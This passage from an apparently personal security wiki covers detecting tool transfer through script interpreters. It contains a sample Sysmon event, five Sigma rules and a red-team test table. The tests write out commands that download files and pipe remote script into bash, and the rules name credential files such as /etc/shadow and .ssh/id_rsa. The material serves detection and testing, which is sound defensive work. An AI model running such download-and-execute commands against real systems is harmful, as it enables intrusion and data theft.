### 2. Sysmon for Windows Telemetry: Process Creation with Network Argument

When `cscript.exe` or `wscript.exe` is invoked to transfer tools, Sysmon Event ID 1 captures the script invocation, and Event ID 3 correlates the outbound TCP handshake:

> [!blue-team] SYSMON_WINDOWS_LOG // EVENT ID 1 PROCESS CREATION
> ```json
> {
>   "Event": {
>     "System": {
>       "Provider": { "Name": "Microsoft-Windows-Sysmon" },
>       "EventID": 1,
>       "TimeCreated": { "SystemTime": "2026-11-05T18:14:22.402Z" }
>     },
>     "EventData": {
>       "RuleName": "technique_id=T1059.005,technique_name=Visual Basic",
>       "UtcTime": "2026-11-05 18:14:22.402",
>       "ProcessId": "7104",
>       "Image": "C:\\Windows\\System32\\cscript.exe",
>       "CommandLine": "cscript.exe /nologo wget.vbs https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/dev/Recon/PowerView.ps1 PowerView.ps1",
>       "CurrentDirectory": "C:\\Users\\Public\\",
>       "User": "CORP\\Administrator",
>       "ParentImage": "C:\\Windows\\System32\\cmd.exe",
>       "ParentCommandLine": "\"cmd.exe\""
>     }
>   }
> }
> ```

---

## 🛡️ Production Sigma Rules for Threat Hunting

### Sigma Rule 01: Suspicious Script Interpreter Ingress Download Command

> [!blue-team] SIGMA_DETECTION // RULE 01: INTERPRETER FILE DOWNLOAD (PYTHON / PHP / RUBY / PERL)
> ```yaml
> title: Suspicious Script Interpreter File Download Command Line
> id: 8d2c4190-3b4e-4f1b-a5d2-9a7c6f082e11
> status: production
> description: Detects inline execution of Python, PHP, Ruby, or Perl utilizing network ingestion libraries or methods to download files.
> references:
>     - https://attack.mitre.org/techniques/T1059/
>     - https://attack.mitre.org/techniques/T1105/
> tags:
>     - attack.execution
>     - attack.t1059.006
>     - attack.command_and_control
>     - attack.t1105
> logsource:
>     category: process_creation
>     product: linux
> detection:
>     selection_interpreters:
>         Image|endswith:
>             - '/python'
>             - '/python2'
>             - '/python2.7'
>             - '/python3'
>             - '/php'
>             - '/ruby'
>             - '/perl'
>     selection_download_keywords:
>         CommandLine|contains:
>             - 'urllib.urlretrieve'
>             - 'urllib.request.urlretrieve'
>             - 'urllib.request.urlopen'
>             - 'file_get_contents'
>             - 'Net::HTTP.get'
>             - 'LWP::Simple'
>             - 'IO::Socket::INET'
>     condition: selection_interpreters and selection_download_keywords
> falsepositives:
>     - Automated administrative or deployment scripts (whitelist specific parent service accounts).
> level: high
> ```

---

### Sigma Rule 02: Windows Script Host Ingress Tool Transfer (CScript / WScript)

> [!blue-team] SIGMA_DETECTION // RULE 02: CSCRIPT/WSCRIPT NETWORK STAGING
> ```yaml
> title: Windows Script Host Ingress Tool Transfer
> id: 4e91f021-d82b-47e2-89a1-cb3519c28e40
> status: production
> description: Detects cscript.exe or wscript.exe executing scripts with arguments containing URLs indicating remote staging.
> references:
>     - https://attack.mitre.org/techniques/T1059.005/
>     - https://attack.mitre.org/techniques/T1105/
> tags:
>     - attack.execution
>     - attack.t1059.005
>     - attack.command_and_control
>     - attack.t1105
> logsource:
>     category: process_creation
>     product: windows
> detection:
>     selection_wsh:
>         Image|endswith:
>             - '\cscript.exe'
>             - '\wscript.exe'
>     selection_url:
>         CommandLine|contains:
>             - 'http://'
>             - 'https://'
>             - 'ftp://'
>     condition: selection_wsh and selection_url
> falsepositives:
>     - Legacy enterprise login scripts fetching central updates (verify script names and destinations).
> level: high
> ```

---

### Sigma Rule 03: Language Interpreter Piped to System Shell

> [!blue-team] SIGMA_DETECTION // RULE 03: FILELESS INTERPRETER-TO-SHELL PIPELINE
> ```yaml
> title: Language Interpreter Output Piped to System Shell
> id: f7a2b918-1e4a-4c22-b519-8d76e4c30a91
> status: production
> description: Detects fileless execution where an interpreter (PHP, Python, Ruby, Perl) streams content directly into the stdin of bash or sh.
> references:
>     - https://attack.mitre.org/techniques/T1059.004/
> tags:
>     - attack.execution
>     - attack.t1059.004
> logsource:
>     category: process_creation
>     product: linux
> detection:
>     selection_shell:
>         Image|endswith:
>             - '/bin/bash'
>             - '/bin/sh'
>             - '/bin/dash'
>     selection_parent_interpreter:
>         ParentImage|endswith:
>             - '/php'
>             - '/python3'
>             - '/python'
>             - '/ruby'
>             - '/perl'
>     condition: selection_shell and selection_parent_interpreter
> falsepositives:
>     - Highly rare in standard production systems; should be investigated immediately.
> level: critical
> ```

---

### Sigma Rule 04: Programmatic Exfiltration via Script HTTP POST Request

> [!blue-team] SIGMA_DETECTION // RULE 04: PROGRAMMATIC SENSITIVE DATA EXFILTRATION
> ```yaml
> title: Programmatic HTTP POST Exfiltration via Interpreter Command Line
> id: e819cb42-9f31-419b-a012-7489e1d89201
> status: production
> description: Detects script interpreter commands explicitly referencing upload endpoints, multipart forms, or reading sensitive files into POST requests.
> references:
>     - https://attack.mitre.org/techniques/T1048.003/
> tags:
>     - attack.exfiltration
>     - attack.t1048.003
> logsource:
>     category: process_creation
>     product: linux
> detection:
>     selection_interpreter:
>         Image|endswith:
>             - '/python'
>             - '/python3'
>             - '/php'
>     selection_post:
>         CommandLine|contains:
>             - 'requests.post'
>             - 'multipart/form-data'
>             - '/upload'
>     selection_sensitive_files:
>         CommandLine|contains:
>             - '/etc/passwd'
>             - '/etc/shadow'
>             - '/etc/hosts'
>             - '.ssh/id_rsa'
>     condition: selection_interpreter and selection_post and selection_sensitive_files
> falsepositives:
>     - Diagnostic tools shipping logs to an authenticated internal telemetry collector.
> level: critical
> ```

---

### Sigma Rule 05: Inline JScript/VBScript Execution via Mshta or Rundll32

> [!blue-team] SIGMA_DETECTION // RULE 05: INLINE PROTOCOL HANDLER ABUSE (MSHTA / RUNDLL32)
> ```yaml
> title: Inline JScript or VBScript Execution via Mshta or Rundll32
> id: c301824a-7182-491a-be92-e4892c9081f3
> status: production
> description: Detects execution of mshta.exe or rundll32.exe utilizing inline javascript: or vbscript: protocol handlers for fileless staging.
> references:
>     - https://attack.mitre.org/techniques/T1218.005/
>     - https://attack.mitre.org/techniques/T1218.011/
> tags:
>     - attack.defense_evasion
>     - attack.t1218.005
>     - attack.t1218.011
> logsource:
>     category: process_creation
>     product: windows
> detection:
>     selection_binary:
>         Image|endswith:
>             - '\mshta.exe'
>             - '\rundll32.exe'
>     selection_protocol:
>         CommandLine|contains:
>             - 'javascript:'
>             - 'vbscript:'
>             - 'about:'
>     condition: selection_binary and selection_protocol
> falsepositives:
>     - Rare legacy administrative tools.
> level: high
> ```

---

## 🎯 8-Point Atomic Red Team Emulation Matrix

To validate SIEM rules, EDR alert correlation, and Auditd tracking, execute the following atomic tests in a controlled staging lab:

<!-- FROSTED ATOMIC RED TEAM TABLE -->
<div class="holo-glass-container holo-purple-accent" style="margin: 20px 0; overflow-x: auto;">
  <div class="holo-shimmer-top"></div>
  <div style="font-family: var(--font-monospace); font-size: 13px; font-weight: 800; color: #b026ff; margin-bottom: 12px; display: flex; justify-content: space-between;">
    <span>⚡ ATOMIC RED TEAM VALIDATION MATRIX // MITRE ATT&amp;CK T1059 &amp; T1105</span>
    <span class="holo-badge holo-badge-purple">PURPLE TEAM READY</span>
  </div>
  
  <table style="width: 100%; border-collapse: collapse; font-size: 11px; background: rgba(7, 11, 18, 0.6);">
    <thead>
      <tr style="border-bottom: 2px solid rgba(176, 38, 255, 0.4); color: #00f0ff;">
        <th style="padding: 10px; text-align: left;">Test ID</th>
        <th style="padding: 10px; text-align: left;">Technique Name</th>
        <th style="padding: 10px; text-align: left;">Execution CLI Command</th>
        <th style="padding: 10px; text-align: left;">Expected Telemetry</th>
        <th style="padding: 10px; text-align: center;">Sensor Verification</th>
      </tr>
    </thead>
    <tbody>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06);">
        <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-CODE-T1059-01</td>
        <td style="padding: 10px; color: #00f0ff;">Python 3 Ingress Download</td>
        <td style="padding: 10px;"><code>python3 -c 'import urllib.request; urllib.request.urlretrieve("http://127.0.0.1/test", "/tmp/test")'</code></td>
        <td style="padding: 10px; color: #00ff66;">Sigma <code>lnx_script_interpreter_download</code> Alert</td>
        <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-purple">Auditd execve</span></td>
      </tr>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06); background: rgba(255, 255, 255, 0.02);">
        <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-CODE-T1059-02</td>
        <td style="padding: 10px; color: #00f0ff;">PHP Fileless Pipe to Bash</td>
        <td style="padding: 10px;"><code>php -r '$lines = @file("http://127.0.0.1/test.sh"); foreach($lines as $l){echo $l;}' | bash</code></td>
        <td style="padding: 10px; color: #00ff66;">Sigma <code>lnx_interpreter_fileless_shell_pipe</code> Alert</td>
        <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-red">Sysmon EID 1</span></td>
      </tr>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06);">
        <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-CODE-T1059-03</td>
        <td style="padding: 10px; color: #00f0ff;">Ruby Net::HTTP Download</td>
        <td style="padding: 10px;"><code>ruby -e 'require "net/http"; File.write("/tmp/rb_test", Net::HTTP.get(URI("http://127.0.0.1/")))'</code></td>
        <td style="padding: 10px; color: #00ff66;">Interpreter Lineage &amp; Network Connect Alert</td>
        <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-cyan">Auditd connect</span></td>
      </tr>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06); background: rgba(255, 255, 255, 0.02);">
        <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-CODE-T1059-04</td>
        <td style="padding: 10px; color: #00f0ff;">Perl LWP Tool Ingress</td>
        <td style="padding: 10px;"><code>perl -e 'use LWP::Simple; getstore("http://127.0.0.1/test", "/tmp/pl_test");'</code></td>
        <td style="padding: 10px; color: #00ff66;">Process Creation with LWP::Simple Arg</td>
        <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-amber">Sysmon-Linux 1</span></td>
      </tr>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06);">
        <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-CODE-T1059-05</td>
        <td style="padding: 10px; color: #00f0ff;">JScript CScript Ingress</td>
        <td style="padding: 10px;"><code>cscript.exe /nologo wget.js http://127.0.0.1/test.ps1 test.ps1</code></td>
        <td style="padding: 10px; color: #00ff66;">Sigma <code>win_cscript_wscript_network_fetch</code> Alert</td>
        <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-cyan">Sysmon Win 1 &amp; 3</span></td>
      </tr>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06); background: rgba(255, 255, 255, 0.02);">
        <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-CODE-T1059-06</td>
        <td style="padding: 10px; color: #00f0ff;">VBScript CScript Ingress</td>
        <td style="padding: 10px;"><code>cscript.exe /nologo wget.vbs http://127.0.0.1/test.ps1 test2.ps1</code></td>
        <td style="padding: 10px; color: #00ff66;">Sysmon EID 1 + EID 11 (FileCreate) Alert</td>
        <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-purple">EID 4688</span></td>
      </tr>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06);">
        <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-CODE-T1218-01</td>
        <td style="padding: 10px; color: #00f0ff;">Mshta Inline JScript Staging</td>
        <td style="padding: 10px;"><code>mshta.exe javascript:a=new ActiveXObject("WinHttp.WinHttpRequest.5.1");close();</code></td>
        <td style="padding: 10px; color: #00ff66;">Sigma <code>win_mshta_rundll32_inline_script</code> Alert</td>
        <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-red">AMSI / Sysmon 1</span></td>
      </tr>
      <tr>
        <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-CODE-T1048-02</td>
        <td style="padding: 10px; color: #00f0ff;">Python POST Exfiltration</td>
        <td style="padding: 10px;"><code>python3 -c 'import urllib.request; ...'</code></td>
        <td style="padding: 10px; color: #00ff66;">Sigma <code>lnx_script_post_exfiltration</code> Alert</td>
        <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-cyan">Sysmon-Linux 3</span></td>
      </tr>
    </tbody>
  </table>
</div>

---

## 🔒 Enterprise Runtime Hardening &amp; Defensive Control Plane

<!-- HOLOGRAPHIC BLUE TEAM HARDENING GRID -->
<div class="holo-glass-container holo-blue-accent holo-grid-bg" style="margin: 20px 0;">
  <div class="holo-shimmer-top"></div>
  <div style="display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(0, 229, 255, 0.35); padding-bottom: 8px; margin-bottom: 14px;">
    <span style="color: #00e5ff; font-weight: bold; font-size: 13px; letter-spacing: 0.8px;">🛡️ DEFENSE-IN-DEPTH: SCRIPT INTERPRETER &amp; WSH CONFINEMENT</span>
    <span class="holo-badge holo-badge-cyan">ENTERPRISE POLICY CONTROLS</span>
  </div>
  
  <div style="display: grid; grid-template-columns: repeat(auto-fit, minmax(240px, 1fr)); gap: 12px;">
    <div class="holo-subpanel" style="border-left: 3px solid #00f0ff;">
      <div style="color: #00f0ff; font-weight: bold; font-size: 11px;">1. APPLOCKER &amp; WDAC RESTRICTIONS</div>
      <div style="color: #a5c5dc; font-size: 10.5px; line-height: 1.5; margin-top: 4px;">
        Enforce Windows Defender Application Control (WDAC) to restrict script engines. Enforce Constrained Language Mode (CLM) across PowerShell and block unapproved <code>.js</code>, <code>.vbs</code>, and <code>.wsf</code> script executions.
      </div>
    </div>
    
    <div class="holo-subpanel" style="border-left: 3px solid #b026ff;">
      <div style="color: #b026ff; font-weight: bold; font-size: 11px;">2. WINDOWS SCRIPT HOST DISABLEMENT</div>
      <div style="color: #a5c5dc; font-size: 10.5px; line-height: 1.5; margin-top: 4px;">
        Disable WSH globally on workstations where VBScript/JScript is unnecessary via the registry:
        <code style="display: block; margin-top: 4px; color: #ffd700;">HKLM\SOFTWARE\Microsoft\Windows Script Host\Settings\Enabled = 0</code>
      </div>
    </div>
    
    <div class="holo-subpanel" style="border-left: 3px solid #ff0055;">
      <div style="color: #ff0055; font-weight: bold; font-size: 11px;">3. LINUX GTFOBINS SUDOERS LOCKDOWN</div>
      <div style="color: #a5c5dc; font-size: 10.5px; line-height: 1.5; margin-top: 4px;">
        Ensure developer interpreters (`python`, `php`, `ruby`, `perl`) are strictly prohibited in <code>/etc/sudoers</code> without password re-authentication. Disallow SUID bits on all installed runtime binaries.
      </div>
    </div>
    
    <div class="holo-subpanel" style="border-left: 3px solid #00ff66;">
      <div style="color: #00ff66; font-weight: bold; font-size: 11px;">4. TLS-INSPECTING EGRESS PROXIES</div>
      <div style="color: #a5c5dc; font-size: 10.5px; line-height: 1.5; margin-top: 4px;">
        Deploy outbound SSL inspection and block anomalous User-Agent signatures (e.g. <code>Python-urllib/*</code>, <code>libwww-perl/*</code>, <code>Ruby</code>, and unauthenticated WinHttp requests) departing from production server subnets.
      </div>
    </div>
  </div>
</div>

</div>

---

## 🔗 Knowledge Graph Neural Connections

* **Parent Operational Domain:** [[Cyber Command Deck|The Codex]] / [[Offensive Security/Offensive Security|01 - Offensive Security]]
* **Windows Transfer Counterpart:** [[Offensive Security/File Transfer|Windows File Transfer Methods & Egress Bypass]]
* **Linux Transfer Counterpart:** [[Offensive Security/Linux File Transfer Methods|Linux Infiltration & Egress: Tactical File Transfer Methodologies]]
* **Upstream Infiltration Shells:** [[Offensive Security/Types Of Shells|Types Of Shells]] | [[Offensive Security/Initial FootHold|Initial FootHold]]
* **Downstream Privilege Escalation:** [[Offensive Security/Privilege Escalation|Privilege Escalation]]
* **Threat Intelligence Dossier:** [[Threat Analyst/ARTEX - AI-Powered Intrusions, Cloud Compromise & Cyber Espionage|ARTEX Agentic Intrusions & Cloud Espionage]]
* **Incident Response & Forensic Triage:** [[00 - Incident Response]]
* **Central Attack Nexus:** [[Attack Surface Telemetry & Threat Defense Nexus]]
* **Design System Reference:** [[Tactical UI Library/Tactical UI Component Library|Tactical UI Component Library]]
* **Holographic Glassmorphic Engine:** [[Tactical UI Library/Holographic Cyber Operational Systems|Holographic Cyber Operational Systems]]